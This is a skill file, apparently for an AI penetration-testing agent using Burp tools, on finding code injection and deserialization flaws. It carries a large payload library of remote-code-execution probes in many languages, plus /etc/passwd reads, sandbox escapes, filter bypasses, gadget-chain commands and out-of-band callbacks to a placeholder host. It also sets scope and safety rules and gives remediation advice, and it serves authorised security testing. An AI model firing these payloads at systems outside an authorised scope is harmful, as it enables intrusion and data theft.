---
skill: code-injection
name: Code Injection Testing
version: 1.0.0
category: injection
severity: critical
owasp: [A03:2021]
cwe: [CWE-94, CWE-95, CWE-96]
tags: [vapt, injection, code, eval, rce]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions, url_encode, base64_encode]
inputs: [target, endpoints, parameter, language_hint]
outputs: [findings.json, poc/, evidence/]
---

# Code Injection

## Purpose
Detect injection of code into contexts where the server interprets it —
`eval`, `exec`, `include`, dynamic imports, deserialization, script
engines — leading to RCE or arbitrary code execution.

## When to Use
- Endpoints with `eval`, `exec`, `system`, `popen`, `Runtime.exec`.
- Template engines evaluating code (not just EL).
- Dynamic `include`/`require`/`import` with user input.
- Deserialization endpoints (Java, PHP, Python, .NET, Ruby).
- "Expression" or "formula" fields.
- "Script" or "plugin" features.
- Any endpoint with `code`, `script`, `expr`, `formula`, `template`,
  `snippet`, `eval` parameter names.

## Preconditions & Signals
- Parameter names like `code`, `expr`, `script`, `formula`.
- Error messages containing language-specific syntax.
- Endpoint evaluates expressions (calculator, formula, rule engine).
- Framework for script execution (GraalJS, Nashorn, Jython, IronPython,
  V8, Lua).
- Deserialization endpoints.

## Agent Workflow
1. **Identify code sinks** — via param names, error messages, framework.
2. **Fingerprint language** — arithmetic probes for each language
   (e.g., `2+2` for Python, `2+2` for JS, `2+2` for Ruby — all `4`;
   use language-specific keywords to differentiate).
3. **Basic code probe** — `1+1`, `'a'+'b'`, etc.
4. **RCE probe** — language-specific:
   - Python: `__import__('os').popen('id').read()`
   - Ruby: `` `id` ``, `system('id')`, `IO.popen('id').read`
   - PHP: `system('id')`, `shell_exec('id')`, `` `id` ``
   - Node: `require('child_process').execSync('id')`
   - Java: `Runtime.getRuntime().exec('id')`
   - .NET: `System.Diagnostics.Process.Start("cmd","/c id")`
5. **OOB probe** — DNS/HTTP callback (`curl COLLAB`, `nslookup COLLAB`).
6. **Confirm** — capture output or callback.
7. **Deserialization probes** — if endpoint deserializes input (Java
   `ObjectInputStream`, PHP `unserialize`, Python `pickle`, .NET
   `BinaryFormatter`, Ruby `Marshal.load`), test with ysoserial /
   ysoserial.net / phpggc / marshalsec.
8. **Confirm** — callback or output.
9. **Evidence** — request/response, execution proof.

## Payload Library

**Fingerprint probes**
```
2+2
'a'+'b'
"a"+"b"
1==1
true
```

**Python**
```
2+2
__import__('os').system('id')
__import__('os').popen('id').read()
__import__('subprocess').check_output('id', shell=True)
eval("__import__('os').popen('id').read()")
exec("import os; os.system('id')")
().__class__.__bases__[0].__subclasses__()
__builtins__['__import__']('os').popen('id').read()
```

**Ruby**
```
2+2
`id`
system('id')
IO.popen('id').read
eval("`id`")
Kernel.system('id')
```

**PHP**
```
2+2
`id`
system('id')
shell_exec('id')
exec('id')
passthru('id')
popen('id','r')
eval('phpinfo();')
assert('system("id")')
include('/etc/passwd')
file_get_contents('/etc/passwd')
```

**Node.js**
```
2+2
require('child_process').execSync('id').toString()
require('child_process').exec('id')
process.mainModule.require('child_process').execSync('id')
global.process.mainModule.require('child_process').exec('id')
eval('require("child_process").execSync("id")')
```

**Java**
```
2+2
Runtime.getRuntime().exec('id')
new java.lang.ProcessBuilder('id').start()
new java.util.Scanner(Runtime.getRuntime().exec('id').getInputStream()).next()
ScriptEngineManager().getEngineByName('js').eval('java.lang.Runtime.getRuntime().exec("id")')
```

**C# / .NET**
```
2+2
System.Diagnostics.Process.Start("cmd","/c id")
System.Diagnostics.Process.Start("powershell","-c whoami")
System.Diagnostics.Process.Start("calc")
```

**Lua**
```
2+2
os.execute('id')
io.popen('id'):read('*a')
```

**Perl**
```
2+2
system('id')
`id`
open(FH,'id|'); print <FH>
```

**Groovy**
```
2+2
"id".execute().text
new ProcessBuilder("id").start().text
```

**Go (via plugin or eval — rare)**
```
2+2
os/exec
```

**Expression-aware payloads (evaluated by JS engine)**
```javascript
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id').toString()
```

**Java deserialization (ysoserial payloads)**
```
(Use ysoserial to generate payload; base64-encode)
CommonsCollections1..7, Spring1, Hibernate1, JRMPClient, URLDNS
```

**PHP deserialization (phpggc)**
```
(Use phpggc -b Monolog/RCE1 system id)
```

**.NET deserialization (ysoserial.net)**
```
(Use ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "cmd /c id" -o base64)
```

**Python deserialization (pickle)**
```
(Use picklecopter / python pickle payload generator)
```

**Ruby deserialization (Marshal)**
```
(Use universal deserialisation gadget research)
```

**OOB exfil (any language)**
```
(curl http://COLLAB/x)
(nslookup COLLAB)
(wget http://COLLAB/x)
(ping -c 1 COLLAB)
```

**Filter bypass — encoding**
```
eval(atob('...base64...'))
__import__('os').system('i'+'d')
__import__('os').system('id'.replace('',''))
```

**Sandbox escape hints**
```
().__class__.__mro__[1].__subclasses__()
[].__class__.__base__.__subclasses__()
process.binding('spawn_sync')
require('fs').writeFileSync('/tmp/x','y')
```

**Read output in response (blind)**
```
__import__('os').popen('id').read()
require('child_process').execSync('id').toString()
`id`
System.Diagnostics.Process.Start("cmd","/c id && echo %CD%")
```

**Write output to accessible location**
```
__import__('os').system('id > /tmp/out')
open('/tmp/out').read()
os.system('id > /var/www/html/out.txt')
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `id` output in response | RCE confirmed |
| OOB callback | Blind RCE confirmed |
| Arithmetic evaluated | Code injection point confirmed |
| Deserialization callback | Deserialization RCE confirmed |
| Error message reflects code | Injection point confirmed |

## False Positives
- Payload reflected but not evaluated.
- Sandbox blocks dangerous calls (still confirmed if arithmetic works).
- WAF blocks payload — retry with encoding.
- Payload only works in one language context.

## Burp MCP Hooks
- `send_http1_request` for each payload.
- `get_proxy_history` for response diffing.
- `set_active_editor_contents` for Repeater; use with Intruder for
  batch payloads.
- `send_burp_collaborator` for OOB payloads; `get_burp_collaborator_interactions`
  to confirm.
- `url_encode` / `base64_encode` for encoding.

## Reporting
Endpoint, parameter, language, payload, execution proof (output /
callback), impact (RCE), CVSS (critical).

## Remediation
- Never `eval`/`exec` user input.
- Use a safe parser / expression evaluator.
- Whitelist allowed values.
- Sandbox script execution (separate process, restricted permissions).
- Do not deserialize untrusted data (use JSON with strict schemas).
- If deserialization is required, use `ObjectInputFilter` (Java), safe
  formats, class allowlists.
- Patch known gadget chains.
- WAF as defence-in-depth.
- Least-privilege process user.
- Cap process spawning.

## Safety & Rules
- Authorized scope only.
- Use harmless proof: `id`, `whoami`, `hostname`, `curl COLLAB`.
- Do not run destructive commands.
- Stop at proof of RCE; do not pivot or establish persistence.
- Do not exfiltrate real data.
- Cap process spawning; rate-limit.
- Log every request.

## References
- OWASP: "Code Injection"
- CWE-94 / CWE-95 / CWE-96
- PortSwigger: "OS command injection" (related), "Deserialization"
- ysoserial / ysoserial.net / phpggc / marshalsec
- "Exploiting Deserialization" research